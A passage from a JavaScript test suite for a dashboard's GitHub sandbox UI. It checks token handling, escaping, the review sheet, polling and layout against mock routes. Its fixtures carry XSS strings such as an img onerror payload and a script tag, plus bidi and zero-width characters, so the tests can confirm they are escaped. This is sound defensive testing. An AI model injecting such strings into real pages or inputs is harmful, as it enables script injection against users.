// t_gh_ui.js — dashboard/aux_github.js, the GitHub sandbox UI (round 3,
// R3-GH3; docs/plans/github-sandbox-2026-10.md §1.2, §1.3, §4, §5.1, §7).
//
// The REAL aux_github.js runs in the mini DOM (_a11y_dom.js) against local
// route tables: no dashboard, no network, no model, no GitHub. A last
// scenario boots it on the REAL index.html (its esc(), toast() and HA()) with
// the REAL Settings shell, and the motion checks run the REAL aux_anim.js on
// the recording library stubs (_anim_stubs.js).
//
//   card      every state (not connected / connected / connector missing),
//             mounted in #sec-github only, hostile strings escaped
//   token     never rendered, never kept, the field emptied on every attempt
//   connect   the §1.3 success and refusal copy, 400/403/409/network answers
//   actions   pause (strict boolean), revoke / disconnect (confirm), drift ack,
//             repo enable, X-Hermes-Nonce, Open GitHub (default browser only)
//   review    header, checks (a tick per warn ack), files, diff (escaped,
//             hidden characters visible, binary collapsed, truncated note),
//             approve gating, the digest + acks sent, every refusal handled,
//             Esc / close never decide, the focus trap, retract
//   toast     the 60 s poll rules, seeding, the toast click, the deep link
//   step      registration through the onboarding hook (before and after the
//             onboarding module), render/wire/save/statusRow/summary
//   motion    only through HermesAnim, instant under reduced motion
"use strict";
const fs = require("fs");
const path = require("path");
const { createWindow, bootDashboard, harness, Event } = require("./_a11y_dom.js");
const AS = require("./_anim_stubs.js");
const T = harness();
const REPO = process.env.HERMES_REPO || path.resolve(__dirname, "..", "..", "..");
const SRC = fs.readFileSync(path.join(REPO, "dashboard", "aux_github.js"), "utf8");
// the code without its comments (the header talks about localStorage, <header>…)
const CODE = SRC.replace(/\/\*[\s\S]*?\*\//g, "").split("\n").filter(function (l) { return !/^\s*\/\//.test(l); })
  .map(function (l) { return l.replace(/\s\/\/ .*$/, ""); }).join("\n");
const ANIM = fs.readFileSync(path.join(REPO, "dashboard", "aux_anim.js"), "utf8");
const INDEX = fs.readFileSync(path.join(REPO, "dashboard", "index.html"), "utf8");
// index.html's own esc(), so the suite escapes exactly like the page
const ESC_SRC = (INDEX.match(/^function esc\(s\)\{.*\}$/m) || [""])[0];

async function scenario(name, fn) {
  try { await fn(); } catch (e) {
    T.check(name + " (ran without throwing)", false, String(e && e.stack || e).split("\n").slice(0, 4).join(" | "));
  }
}
const NOW = Math.floor(Date.now() / 1000);
// obviously fake; never a real credential
const TOKEN = "github_pat_11FAKEFAKE0000_thisIsATestTokenNotARealOne0123456789zz";
const ID1 = "ghc-0123456789ab", ID2 = "ghc-ba9876543210", ID3 = "ghc-00000000ffff";
const HOSTILE = '<img src=x onerror=alert(1)>';

// ---------------------------------------------------------------------------
// fixtures
// ---------------------------------------------------------------------------
function statusOff(extra) {
  return Object.assign({ ok: true, connected: false, kind: null, login: null, repos: [], enabled: [],
    pending: 0, drift: [], attention: [], ambient: null, writes_paused: false,
    paused: { by_owner_switch: false, switch: null, holds: [] }, push_budget: { limit: 10, used: 0, left: 10 },
    check: { last: null, ok: null, error: null, next: null }, ruleset: {}, headline: "" }, extra || {});
}
function statusOn(extra) {
  return Object.assign({
    ok: true, connected: true, kind: "fine_grained_pat", login: "octo-owner", user_id: 42,
    expires_at: NOW + Math.round(29.5 * 86400), expires_in_days: 29.5, no_expiry: false,
    writes_paused: false, paused: { by_owner_switch: false, switch: null, holds: [] },
    repos: [
      { full_name: "octo-owner/site", private: true, default_branch: "main",
        protection: { state: "protected", text: "main protected: blocks force-push" },
        enabled: true, listed: true, writable: true, writes_ok: true, writes_blocked: null,
        sandbox: "/Users/you/HermesSandbox/github/octo-owner/site", prepared: true, last_check: NOW - 3600 },
      { full_name: "octo-owner/pub", private: false, default_branch: "trunk",
        protection: { state: "not_protected", text: "trunk not protected",
                      gap_text: "GitHub isn't enforcing rules on trunk for this repository." },
        enabled: false, listed: true, writable: true, writes_ok: false, writes_blocked: "not enabled",
        enable_blocked: null, sandbox: "/Users/you/HermesSandbox/github/octo-owner/pub", prepared: false }
    ],
    enabled: ["octo-owner/site"], pending: 0,
    drift: [{ repo: "octo-owner/site", branch: "hermes/odd", sha: "a".repeat(40), kind: "unknown",
              seen_at: NOW - 60, acked: false }],
    attention: [{ id: "drift:octo-owner/site:hermes/odd", level: "bad", since: NOW - 60, repo: "octo-owner/site",
                  text: "Something other than Hermes pushed to hermes/odd on octo-owner/site." }],
    ambient: null,
    push_budget: { limit: 10, used: 2, left: 8 },
    check: { last: NOW - 600, ok: true, error: null, next: NOW + 20000 },
    ruleset: { recommended: { name: "Hermes: protect the default branch", rules: [{ type: "deletion" }] },
               light: { name: "Hermes: no force-push or deletion", rules: [{ type: "non_fast_forward" }] },
               path: "Settings › Rules › Rulesets › New ruleset › Import a ruleset",
               text: "With this rule nobody, including you, can push straight to main." },
    headline: "Hermes keeps your GitHub key in a file only your account can read.",
    sandbox_root: "/Users/you/HermesSandbox/github"
  }, extra || {});
}
const AMBIENT = { checked_at: NOW - 30, any: true, gh: true, keychain: false, ssh: false, env: false,
  items: [
    { id: "gh", present: true, title: "GitHub CLI", detail: "The GitHub CLI is signed in. Any program can get its token with `gh auth token`.",
      commands: [{ label: "Sign it out", cmd: "gh auth logout --hostname github.com" }] },
    { id: "ssh", present: false, title: "SSH key", detail: "", commands: [] }],
  note: "Hermes only reads names and settings here.", accept_text: "Or accept it knowingly." };
function summary(id, extra) {
  return Object.assign({ id: id, repo: "octo-owner/pub", private: false, branch: "hermes/fix-copy", slug: "fix-copy",
    mode: "new", state: "pending", title: "Fix the copy", stat: { files: 3, add: 4, del: 1, bytes: 2500 },
    approvable: true, blocked: false, needs_ack: ["C-unicode", "C-unicode:2", "C-secret-shape", "C-binary"], confirm_public: true,
    requested_at: NOW - 300, expires_at: NOW + 80000, decided_at: null, decision: null, pushed_sha: null,
    pr: { number: null, url: null, draft: true }, error: null, default_branch: "main", parent: "b".repeat(40),
    source: "hub", retracted_at: null, review_url: "#github-review=" + id }, extra || {});
}
const DIFF = [
  "diff --git a/README.md b/README.md",
  "index 1111111..2222222 100644",
  "--- a/README.md",
  "+++ b/README.md",
  "@@ -1,2 +1,3 @@",
  " # Site",
  "-old line",
  "+<script>alert('diff')</script>",
  "+" + HOSTILE,
  "+abc\u202Edef\u200Bghi",
  "diff --git a/logo.png b/logo.png",
  "new file mode 100644",
  "index 0000000..3333333",
  "Binary files /dev/null and b/logo.png differ",
  ""
].join("\n");
function change(id, extra) {
  return Object.assign(summary(id), {
    title: "Fix " + HOSTILE + " `@octocat`",
    body: "Body <script>x()</script> with ``@team`` and \u27e6U+202E\u27e7 marker",
    checks: [
      { id: "C-unicode", level: "warn", ack: "C-unicode", text: "2 added lines contain hidden characters, shown as \u27e6U+\u2026\u27e7 in the samples.",
        samples: [{ path: "README.md", line: 3, sample: "abc\u27e6U+202E\u27e7def" }, { path: "src/<b>x</b>.js", line: 9, sample: HOSTILE }], total: 5 },
      { id: "C-unicode", level: "warn", ack: "C-unicode:2", text: "1 file name contains hidden characters (shown as \u27e6U+\u2026\u27e7).",
        samples: [{ path: "a\u27e6U+200B\u27e7b.txt", line: 0, sample: "a\u27e6U+200B\u27e7b.txt" }], total: 1 },
      { id: "C-secret-shape", level: "warn", ack: "C-secret-shape", text: "The description contains something shaped like a credential " + HOSTILE + "." },
      // what the merged server sends (aux_ghchanges.py, E02): every binary file
      // is a WARNING with its own ack, never an info row
      { id: "C-binary", level: "warn", ack: "C-binary", text: "logo.png is a binary file (2048 bytes, sha256 0123456789abcdef). " +
        "Its content is not in the diff and cannot be shown here: tick only if you know what this file is.", path: "logo.png",
        size: 2048, sha256: "0123456789abcdef".repeat(4), preview: false, preview_truncated: false },
      { id: "C-symlink", level: "info", text: "docs/latest is a symbolic link to v2.", path: "docs/latest" },
      { id: "C-public", level: "confirm", text: "I understand this is public. It is visible to everyone the moment it is pushed." }
    ],
    files: [
      { path: "README.md", old_path: null, status: "M", old_mode: "100644", new_mode: "100644", add: 3, del: 1, binary: false, size: 400 },
      { path: "logo.png", old_path: null, status: "A", old_mode: "000000", new_mode: "100644", add: null, del: null, binary: true, size: 2048 },
      { path: "src/" + HOSTILE + ".sh", old_path: "src/old.sh", status: "R", old_mode: "100644", new_mode: "100755", add: 1, del: 0, binary: false, size: 52 }
    ],
    diff: DIFF, diff_truncated: false, digest: "d".repeat(64), tree: "c".repeat(40), commit: "e".repeat(40),
    base: { branch: "main", sha: "abc1234" + "0".repeat(33), at: NOW - 7200 },
    pr_footer: "Opened by Hermes Assistant from a local sandbox, after you approved it on mac at <the time you approve>. Change " + id + ".",
    sanitized: { comments_stripped: 1, mentions: 2, title_cut: false, body_cut: false, hidden_chars: 0 },
    target_ref: "refs/heads/hermes/fix-copy", author: { name: "octo-owner", email: "42+octo-owner@users.noreply.github.com" }
  }, extra || {});
}

const BASE_HTML = "<!doctype html><html><head></head><body>" +
  '<header id="hdr"><button id="hdr-btn">menu</button></header>' +
  '<main id="view-mind"><section id="sec-github" class="set-panel"><div class="set-body">' +
  "<div data-legacy-slot></div></div></section></main>" +
  '<button id="outside">outside</button>' +
  '<div class="toast" id="toast" role="status" aria-live="polite"></div>' +
  '<div id="onb-sheet"><div class="onb-body"></div><button type="button" class="onb-b onb-go">Continue</button></div>' +
  "</body></html>";

// a page: the mini DOM + index.html's esc() + a recording toast() + this file
async function page(o) {
  o = o || {};
  const w = createWindow({ html: o.html || BASE_HTML, media: o.media });
  w.__routes = Object.assign({ "/api/github/status": statusOff() }, o.routes || {});
  w.__defaultRoute = { __status: 404, body: { ok: false, error: "no route" } };
  w.__opened = [];
  w.open = function (u, t, f) { w.__opened.push([u, t, f]); return null; };
  w.__replaced = [];
  w.history.replaceState = function (s, t, u) { w.__replaced.push(u); w.location.hash = ""; };
  w.__logs = [];
  w.console = { log: function () { w.__logs.push([].slice.call(arguments).join(" ")); },
                warn: function () { w.__logs.push([].slice.call(arguments).join(" ")); },
                error: function () { w.__logs.push([].slice.call(arguments).join(" ")); },
                info: function () {}, debug: function () {} };
  if (o.hash) w.location.hash = o.hash;
  if (o.esc !== false) w.__run(ESC_SRC, "esc.js");
  w.__toasts = [];
  if (o.toast !== false) {
    w.__run("function toast(msg, ms){ var t = document.getElementById('toast'); __toasts.push([msg, ms]);" +
      " if (t) { t.textContent = msg; t.classList.add('on'); } }", "toast.js");
  }
  if (o.before) o.before(w);
  w.__run(SRC, "aux_github.js");
  await w.__tick(12);
  return w;
}
const G = function (w) { return w.hermesGitHub; };
function calls(w, p, method) {
  return w.__fetches.filter(function (f) {
    return f.url.split("?")[0] === p && (!method || ((f.init && f.init.method) || "GET") === method);
  });
}
function bodies(w, p) { return calls(w, p, "POST").map(function (f) { return JSON.parse(f.init.body || "{}"); }); }
function card(w) { return w.document.getElementById("mind-extra-github"); }
function sheet(w) { return w.document.getElementById("gh-review"); }
function txt(el) { return el ? el.textContent : ""; }
function html(el) { return el ? el.innerHTML : ""; }
async function mountCard(w) { await w.mindExtras(); await w.__tick(12); return card(w); }
function change_(el, v) { el.checked = !!v; el.dispatchEvent(new Event("change", { bubbles: true })); }
function input_(el, v) { el.value = v; el.dispatchEvent(new Event("input", { bubbles: true })); }
// what can be read with every chevron closed: nothing inside a [hidden] fold, a closed <details> or a control
function seen(el) {
  if (!el) return "";
  if (el.nodeType === 3) return el.textContent;
  if (el.nodeType !== 1 || el.hidden || /^(button|svg|style)$/.test(el.localName)) return "";
  if (el.localName === "details" && !el.hasAttribute("open")) return seen(el.querySelector("summary"));
  return Array.from(el.childNodes).map(seen).join("");
}
function repoRow(c, name) { return Array.from(c.querySelectorAll(".gh-row[data-repo]")).filter(function (r) { return r.getAttribute("data-repo") === name; })[0]; }
function deferred() { let res; const p = new Promise(function (r) { res = r; }); return { p: p, resolve: res }; }
// no LIVE markup from a hostile string: no element it could have created and
// no event-handler attribute (a string inside an attribute VALUE is inert, and
// innerHTML serialises it unescaped, so the string test alone would lie)
function liveMarkup(el) {
  const bad = [];
  if (!el) return bad;
  Array.from(el.querySelectorAll("*")).forEach(function (x) {
    if (/^(img|script|iframe|object|embed)$/.test(x.localName)) bad.push(x.localName);
    x.getAttributeNames().forEach(function (n) { if (/^on/.test(n)) bad.push(x.localName + "@" + n); });
  });
  return bad;
}
function noRaw(el) { return liveMarkup(el).length === 0 && html(el).indexOf("<script>") < 0; }
function everything(w) {      // every place a token could have leaked to
  return w.document.documentElement.outerHTML + "\n" + JSON.stringify(G(w).state) + "\n" +
    JSON.stringify(Array.from({ length: w.localStorage.length }, function (_, i) {
      return [w.localStorage.key(i), w.localStorage.getItem(w.localStorage.key(i))];
    })) + "\n" + w.__logs.join("\n");
}

(async function main() {
  console.log("aux_github.js: card, connect wizard, review sheet, toast poll, onboarding step");

  // =========================================================================
  await scenario("surface", async function () {
    const w = await page({ esc: false, toast: false });
    T.check("evaluates with no esc(), toast() or HermesAnim (typeof-guarded)", !!G(w) && G(w).v === 1);
    T.check("exposes openCard / openReview / connectHTML", typeof G(w).openCard === "function" &&
      typeof G(w).openReview === "function" && typeof G(w).connectHTML === "function");
    T.check("boot made ONE local status read and nothing else",
      w.__fetches.length === 1 && w.__fetches[0].url === "/api/github/status?scan=0", w.__fetches.map(function (f) { return f.url; }));
    T.check("not connected at boot: no poll timer", !w.__intervals.some(function (i) { return i.ms === 60000; }));
    w.__run(SRC, "aux_github.js (again)");
    T.check("a second eval is a no-op (no double mindExtras chain)", w.__fetches.length === 1);
    T.check("source has zero emoji", !/[\u{1F300}-\u{1FAFF}\u2600-\u27BF\u{1F000}-\u{1F2FF}]/u.test(SRC.replace(/\u27e6|\u27e7/g, "")));
    T.check("code never touches localStorage / sessionStorage", !/localStorage|sessionStorage/.test(CODE));
    T.check("code never logs", !/console\.(log|warn|error|info)/.test(CODE));
    // markup it WRITES never carries data-act (the onboarding sheet owns it); the one selector
    // that READS the sheet's own Skip button is `[data-act="skip"]`, with no space before it
    T.check("code writes no data-act attribute (the onboarding sheet owns it)", !/[\s"']data-act=/.test(CODE));
    T.check("...the only mention is the selector for the sheet's own Skip", (CODE.match(/data-act=/g) || []).length === 1 &&
      /\[data-act="skip"\]/.test(CODE));
    T.check("code never writes a <header>", !/<header/.test(CODE));
    T.check("motion only through HermesAnim (no direct Motion / gsap / anime / .animate)",
      !/\b(Motion|gsap|anime)\./.test(CODE) && !/\.animate\(/.test(CODE));
  });

  // =========================================================================
  await scenario("css laws", async function () {
    const w = await page({ routes: { "/api/github/status": statusOff() } });
    await mountCard(w);
    const css = w.document.getElementById("gh-css");
    const t = css ? css.textContent : "";
    T.check("one <style id=gh-css> in <head>", !!css && css.parentNode === w.document.head);
    T.check("no transition: all", !/transition\s*:\s*all/.test(t));
    T.check("explicit transition-property", /transition-property:/.test(t));
    T.check("OS reduced-motion block", /@media \(prefers-reduced-motion:reduce\)/.test(t));
    T.check("in-app reduce switch block", /:root\[data-reduce\] \.gh-b/.test(t));
    T.check("no theme token is re-declared (inherits index.html's palette)",
      !/--(ink|ground|iris|muted|faint|hairline|field|ok|warn|bad|glass|edge)\s*:/.test(t));
    T.check("the diff scrolls sideways and is monospace", /\.ghd-body\{overflow-x:auto\}/.test(t) && /\.ghd-l\{[^}]*monospace/.test(t));
    // homogeneity pass: the button is 32px to the eye (the system button)
    // and its ::after keeps the 40px TARGET: the inset starts inside the 1px
    // border, so 30 + 2 x 5px (4px made it 38)
    T.check("buttons are >=40px targets (32px box with a 1px border + a 5px ::after either side)",
      /\.gh-b\{[^}]*position:relative[^}]*min-height:32px/.test(t) &&
      /\.gh-b::after\{content:'';position:absolute;inset:-5px 0\}/.test(t));
    await mountCard(w);
    T.check("re-mounting adds no second style", w.document.querySelectorAll("#gh-css").length === 1);
  });

  // =========================================================================
  await scenario("card: not connected", async function () {
    const w = await page({ routes: { "/api/github/status": statusOff() } });
    const c = await mountCard(w);
    const body = w.document.querySelector("#sec-github .set-body");
    T.check("mounted inside #sec-github .set-body", !!c && c.parentNode === body);
    T.check("...before the legacy slot", c && c.nextElementSibling && c.nextElementSibling.hasAttribute("data-legacy-slot"));
    T.check("card classes follow the Settings convention", c && c.className === "card glass set-legacy");
    const t = txt(c);
    const C = G(w).COPY;
    T.check("§1.3 paragraph 1", t.indexOf(C.p1) >= 0);
    T.check("§1.3 paragraph 2", t.indexOf(C.p2) >= 0);
    const lis = c.querySelectorAll("ul.ghc-steps li");
    T.check("§1.3 numbered list (3 items, bold words)", lis.length === 3 &&
      lis[0].textContent === "Open GitHub. The form is filled in for you." &&
      lis[1].querySelector("b").textContent === "Only select repositories" &&
      lis[2].querySelector("b").textContent === "Generate token");
    T.check("'Open GitHub to create the token'", !!c.querySelector('button[data-gh="open"]') &&
      txt(c.querySelector('button[data-gh="open"]')).trim() === "Open GitHub to create the token");
    T.check("'Check token'", txt(c.querySelector('button[data-gh="check"]')).trim() === "Check token");
    T.check("no Skip button in Settings", !c.querySelector('button[data-gh="skip"]'));
    const tok = c.querySelector("input[data-gh-token]");
    T.check("token field: password, autocomplete=off, spellcheck=false", !!tok && tok.getAttribute("type") === "password" &&
      tok.getAttribute("autocomplete") === "off" && tok.getAttribute("spellcheck") === "false");
    T.check("token label + placeholder + helper", t.indexOf("Token") >= 0 && tok.getAttribute("placeholder") === "github_pat_\u2026" &&
      t.indexOf("Stored only on this Mac, readable only by your account. Never shown again.") >= 0);
    const lab = c.querySelector('label[for="' + tok.id + '"]');
    T.check("the token field has a <label for>", !!lab && lab.textContent === "Token");
    T.check("repositories field (optional, one per line)", !!c.querySelector("textarea[data-gh-repos]") &&
      t.indexOf("Which repositories?") >= 0);
    T.check("not connected: no ambient/changes/access reads (no subprocess scan for nothing)",
      calls(w, "/api/github/ambient").length === 0 && calls(w, "/api/github/changes").length === 0 && calls(w, "/api/access").length === 0);
    T.check("not connected: no poll timer", !w.__intervals.some(function (i) { return i.ms === 60000; }));
  });

  // =========================================================================
  // the page of its own (2026-12-23): "not sure why i dont see anything there"
  await scenario("page: not connected says so, and is three steps", async function () {
    const w = await page({ routes: { "/api/github/status": statusOff() } });
    const c = await mountCard(w), h = c.querySelector("h2");
    T.check("the first thing on the page is that GitHub is not connected", txt(h) === "GitHub is not connected" && c.querySelector("h2,h3,h4,p,label") === h);
    T.check("...and the next sentence says that is why nothing is listed, and what will be here",
      /^That is why nothing is listed here\. Once it is connected, this page shows your repositories, the changes waiting for your review and the recent pushes\.$/.test(txt(h.nextElementSibling)), txt(h.nextElementSibling));
    const steps = c.querySelectorAll("ol.ghc-do>li");
    T.check("three numbered steps, each with its own control inside", steps.length === 3 && !!steps[0].querySelector("textarea[data-gh-repos]") &&
      !!steps[1].querySelector('button[data-gh="open"]') && !!steps[2].querySelector("input[data-gh-token]") && !!steps[2].querySelector('button[data-gh="check"]'), steps.length);
    const filled = c.querySelectorAll(".gh-go");
    T.check("exactly one filled button: Check token", filled.length === 1 && filled[0].getAttribute("data-gh") === "check", filled.length);
    const C = G(w).COPY, s = seen(c);
    T.check("everything the owner is told is in plain sight: no chevron on this page", !c.querySelector(".set-chev,.set-fold,details") &&
      [C.sub, C.p1, C.p2, C.tokenHelp, C.reposHelp].every(function (x) { return s.indexOf(x) >= 0; }));
    const may = c.querySelector(".ghc-may");
    T.check("what Hermes may and may not do is a list", may.querySelectorAll("ul").length === 2 && may.querySelectorAll("li").length === C.may.length + C.never.length);
    // the same component in first-run setup and under Update key
    T.check("connectHTML is one component: the form alone has the same three steps", (function () {
      const d = w.document.createElement("div"); d.innerHTML = G(w).connectHTML({ err: "", busy: false }, "t1", { intro: false, update: true });
      return d.querySelectorAll("ol.ghc-do>li").length === 3 && !d.querySelector(".ghc-may");
    })());
  });

  await scenario("page: what is wrong is said with every chevron closed", async function () {
    const HOLD = "Your GitHub key can now change repository settings, which Hermes refuses.";
    const REACH = "Hermes tried writing to one other public repository of yours and could not. That is a sample, not a proof.";
    const BLOCK = "Pushing a hermes/ branch runs deploy.yml, which reads the secret DEPLOY_KEY.";
    const MOVED = "octo-owner/old was renamed on GitHub: remove it and add it under its new name.";
    const st = statusOn({ writes_paused: true, expires_at: NOW + 3 * 86400 + 60, expires_in_days: 3.0, write_reach: "sampled", write_reach_note: REACH,
      paused: { by_owner_switch: false, switch: null, holds: [{ id: "permission", text: HOLD, since: NOW - 60 }] },
      check: { last: NOW - 600, ok: false, error: "no connection", next: NOW + 1200 } });
    st.attention.push({ id: "hold:permission", level: "bad", since: NOW - 60, text: HOLD },
      { id: "expiring", level: "warn", since: NOW - 60, text: "Your GitHub key expires in 3 days. Create a new one with Update key in Settings › GitHub and paste it there." });
    st.repos[1].enable_blocked = BLOCK;
    st.repos.push(Object.assign({}, st.repos[0], { full_name: "octo-owner/old", enabled: false, moved: true, moved_reason: MOVED }),
      Object.assign({}, st.repos[0], { full_name: "octo-owner/err", check_error: "timed out" }),
      Object.assign({}, st.repos[0], { full_name: "octo-owner/dim", protection: { state: "unknown" } }));
    st.pending = 2;
    // what _gh_writes_allowed answers for EVERY row while anything is held
    st.repos.forEach(function (x) { x.writes_ok = false; x.writes_blocked = "GitHub writes are paused: " + HOLD; });
    const w = await page({ routes: { "/api/github/status": st, "/api/github/ambient": { ok: true, ambient: AMBIENT },
      "/api/github/changes": { __status: 500, body: { ok: false, error: "not available" } }, "/api/access": { dirs: [] } } });
    const c = await mountCard(w), s = seen(c);
    T.check("every chevron is closed to begin with", c.querySelectorAll(".set-chev").length >= 6 &&
      Array.from(c.querySelectorAll(".set-chev")).every(function (b) { return b.getAttribute("aria-expanded") === "false" && w.document.getElementById(b.getAttribute("aria-controls")).hidden; }));
    T.check("no fold's id can be cleared by expand.js", Array.from(c.querySelectorAll(".set-fold")).every(function (f) { return f.id && !/^mind-extra-/.test(f.id); }));
    [["a hold", HOLD], ["a push that was not Hermes", "Something other than Hermes pushed to hermes/odd"], ["the key's unproven reach", REACH],
      ["a key about to expire", "(in 3 days)"], ["a check that failed", "The last check with GitHub failed"], ["why a repository cannot be enabled", BLOCK],
      ["a repository that moved", MOVED], ["a repository whose check failed", "The last check failed: timed out"], ["a default branch nobody could read the rule of", "main protection unknown"],
      ["a default branch without a rule", "trunk is not protected"], ["changes that did not load, and how many wait", "Could not load the changes and the recent pushes (2 waiting for your review)"],
      ["broader access on this Mac", "Found: GitHub CLI"], ["that nothing can be pushed now", "Hermes can push nothing right now"], ["that writes are held", "Held"]
    ].forEach(function (x) { T.check("in plain sight: " + x[0], s.indexOf(x[1]) >= 0, s.slice(0, 900)); });
    T.check("the server's sentence does not send the owner to the page they are on, or to the one the card left", s.indexOf("Create a new one with Update key.") >= 0 && !/Settings › (Connections|GitHub)/.test(s));
    T.check("a hold is told once, not in every repository's row", s.split(HOLD).length === 2 && Array.from(c.querySelectorAll(".gh-row[data-repo]")).every(function (x) { return txt(x).indexOf(HOLD) < 0; }));
    T.check("the worst stands first, and the server's order within it", Array.from(c.querySelectorAll(".gh-att[data-id]")).map(function (x) { return x.getAttribute("data-id"); }).join() ===
      "drift:octo-owner/site:hermes/odd,hold:permission,expiring");
    T.check("a renamed repository's row has the Remove it asks for on the line; one that is only off keeps Enable there", (function () {
      const vis = function (n) { return Array.from(repoRow(c, n).querySelectorAll("button[data-gh]")).filter(function (b) { return !b.closest(".gh-rf") && !b.classList.contains("set-chev"); }).map(txt).join(); };
      return vis("octo-owner/old") === "Remove" && repoRow(c, "octo-owner/old").querySelectorAll('[data-gh="repo-off"]').length === 1 && vis("octo-owner/pub") === "Enable" && vis("octo-owner/err") === "";
    })());
    T.check("why one cannot be enabled is said as that", seen(repoRow(c, "octo-owner/pub")).indexOf("Cannot be enabled: " + BLOCK) > 0);
    const go = c.querySelectorAll(".gh-go");
    T.check("under a hold a new key lifts, that Update key is the one filled button", go.length === 1 && go[0].getAttribute("data-gh") === "update-go" && go[0].getAttribute("data-id") === "hold:permission", go.length);
    const sent = calls(w, "/api/github/revoke").length + calls(w, "/api/github/drift/ack").length;
    w.__click(c.querySelector('button[data-gh="go-revoke"]')); await w.__tick(4);
    T.check("a push that was not Hermes: its row leads to Revoke now, and sends nothing", w.document.activeElement === c.querySelector('button[data-gh="revoke"]') &&
      !w.document.getElementById("gh-fold-key").hidden && c.querySelector('[aria-controls="gh-fold-key"]').getAttribute("aria-expanded") === "true" &&
      calls(w, "/api/github/revoke").length + calls(w, "/api/github/drift/ack").length === sent);
    T.check("nothing says all is well over changes that could not be read", !c.querySelector("[data-gh-none]") && s.indexOf("Nothing is waiting") < 0);
    T.check("a key that has to be replaced has the way to it in its row", c.querySelectorAll('.gh-att button[data-gh="update-go"]').length === 2);
    w.__click(c.querySelector('.gh-att button[data-gh="update-go"]')); await w.__tick(6);
    T.check("...which opens the same form as Update key", !!card(w).querySelector("textarea[data-gh-repos]") && card(w).querySelectorAll(".gh-go").length === 1);
  });

  await scenario("page: a failure stays in sight, and nothing old is said as new", async function () {
    const T0 = NOW - 600, ok = { last: T0, ok: true, error: null, next: NOW + 9 }, bad = { last: NOW, ok: false, error: "rate limited", next: NOW + 9 };
    const base = function (x) { return statusOn(Object.assign({ drift: [], attention: [], check: ok }, x || {})); };
    let post = base();
    const w = await page({ routes: { "/api/github/status": base(), "/api/github/ambient": { ok: true, ambient: { items: [] } }, "/api/access": { dirs: [] },
      "/api/github/changes": { ok: true, pending: 0, changes: [] }, "/api/github/check": function () { return post; } } });
    await mountCard(w);
    const press = async function () { w.__click(card(w).querySelector('[data-gh="check-now"]')); await w.__tick(10); };
    const fail = function () { return card(w).querySelector("[data-gh-checkfail]"); };
    await press();
    T.check("Check now that worked says so", /Checked with GitHub just now\./.test(seen(card(w))) && !fail());
    await G(w).poll(true); await w.__tick(8);
    T.check("...still after a poll that knows no newer check", /Checked with GitHub just now\./.test(seen(card(w))));
    w.__routes["/api/github/status"] = base({ check: bad }); await G(w).poll(true); await w.__tick(8);
    T.check("a later check that failed is in plain sight, and the old good answer is gone", !!fail() && /rate limited/.test(txt(fail())) && !/just now/.test(seen(card(w))), seen(card(w)).slice(0, 300));
    post = { __status: 409, body: { ok: false, error: "busy", hint: "Hermes is already checking with GitHub." } }; await press();
    T.check("...and a refused Check now does not hide it", !!fail() && /already checking/.test(seen(card(w))));
    post = base({ check: bad }); await press();
    T.check("...a Check now that fails itself says it once", !fail() && seen(card(w)).split("rate limited").length === 2);
    // the changes: read once as empty, then not readable
    T.check("(setup) nothing waited", !!card(w).querySelector("[data-gh-none]"));
    w.__routes["/api/github/changes"] = { __status: 500, body: { ok: false } };
    w.__routes["/api/github/status"] = base({ pending: 1, pending_ids: [ID1] }); await G(w).poll(true); await w.__tick(10);
    const s = seen(card(w));
    T.check("an empty list that could not be read again claims nothing", !/Nothing is waiting|No recent pushes/.test(s) &&
      /Could not load the changes and the recent pushes \(1 waiting for your review\)/.test(s), s);
    // the status itself
    w.document.getElementById("view-mind").appendChild(Object.assign(w.document.createElement("section"), { id: "sec-connections" }));
    await w.mindExtras(); await w.__tick(8);
    w.__routes["/api/github/status"] = { __status: 404, body: { ok: false } }; await G(w).poll(true); await w.__tick(8);
    T.check("a status that could not be read says so at once, on the page and on the line in Connections", /Restart the dashboard to load it\. This is what was last read\./.test(seen(card(w))) &&
      /could not be refreshed/.test(txt(w.document.getElementById("set-gh-line"))), seen(card(w)).slice(0, 300));
    w.__routes["/api/github/status"] = base(); w.__routes["/api/github/changes"] = { ok: true, pending: 0, changes: [] }; await G(w).poll(true); await w.__tick(8);
    T.check("...and is gone with the next good one", !/last read|could not be refreshed/.test(seen(card(w)) + txt(w.document.getElementById("set-gh-line"))));
  });

  await scenario("page: a redraw with nothing new touches nothing", async function () {
    const w = await page({ routes: { "/api/github/status": statusOn({ drift: [], attention: [] }), "/api/github/ambient": { ok: true, ambient: { items: [] } }, "/api/access": { dirs: [] },
      "/api/github/changes": { ok: true, pending: 1, changes: [summary(ID1)] } } });
    let c = await mountCard(w);
    w.__click(c.querySelector('[data-fold="rule"]')); await w.__tick(2);
    const pre = w.document.getElementById("gh-rule-json"); pre.focus(); pre.scrollTop = 80;
    await G(w).poll(true); await w.__tick(8);
    T.check("a poll that brings nothing leaves the rule, its place and the keyboard alone", w.document.getElementById("gh-rule-json") === pre && w.document.activeElement === pre && pre.scrollTop === 80);
    w.__routes["/api/github/changes"] = { ok: true, pending: 2, changes: [summary(ID1), summary("ghc-00000000aaaa", { title: "Second" })] };
    w.__routes["/api/github/status"] = statusOn({ drift: [], attention: [], pending: 2, pending_ids: [ID1, "ghc-00000000aaaa"] });
    await G(w).poll(true); await w.__tick(8);
    const p2 = w.document.getElementById("gh-rule-json");
    T.check("...one that does draws the card, and the rule keeps both", p2 !== pre && w.document.activeElement === p2 && p2.scrollTop === 80 && !w.document.getElementById("gh-fold-rule").hidden);
    // read out alone, no two buttons are the same
    c = card(w);
    const names = Array.from(c.querySelectorAll('button[data-gh="review"],button[data-gh="repo-on"],button[data-gh="repo-off"],.set-chev')).map(function (b) { return b.getAttribute("aria-label") || txt(b); });
    T.check("every Review, Enable, Remove and chevron names what it is for", names.length > 6 && new Set(names).size === names.length && names.indexOf("Review: Second") >= 0, names);
    // a held key: once on a button, as text in a field
    w.hermesSetOne = { once: function (ev) { ev.preventDefault(); } };
    w.__click(c.querySelector('[data-gh="update-key"]')); await w.__tick(6); c = card(w);
    const held = function (el) { const ev = new w.KeyboardEvent("keydown", { key: "Enter", repeat: true, bubbles: true, cancelable: true }); el.focus(); el.dispatchEvent(ev); return ev.defaultPrevented; };
    T.check("a held key presses a button once and types in the list", held(c.querySelector('[data-gh="check-now"]')) && !held(c.querySelector("textarea[data-gh-repos]")));
    T.check("Update key's list is not called optional: it decides what is kept", !/optional/i.test(txt(c.querySelector(".ghc ol")).split("Create the token")[0]));
  });

  await scenario("page: the one filled button is a step that can be taken", async function () {
    const at = async function (x, ch) {
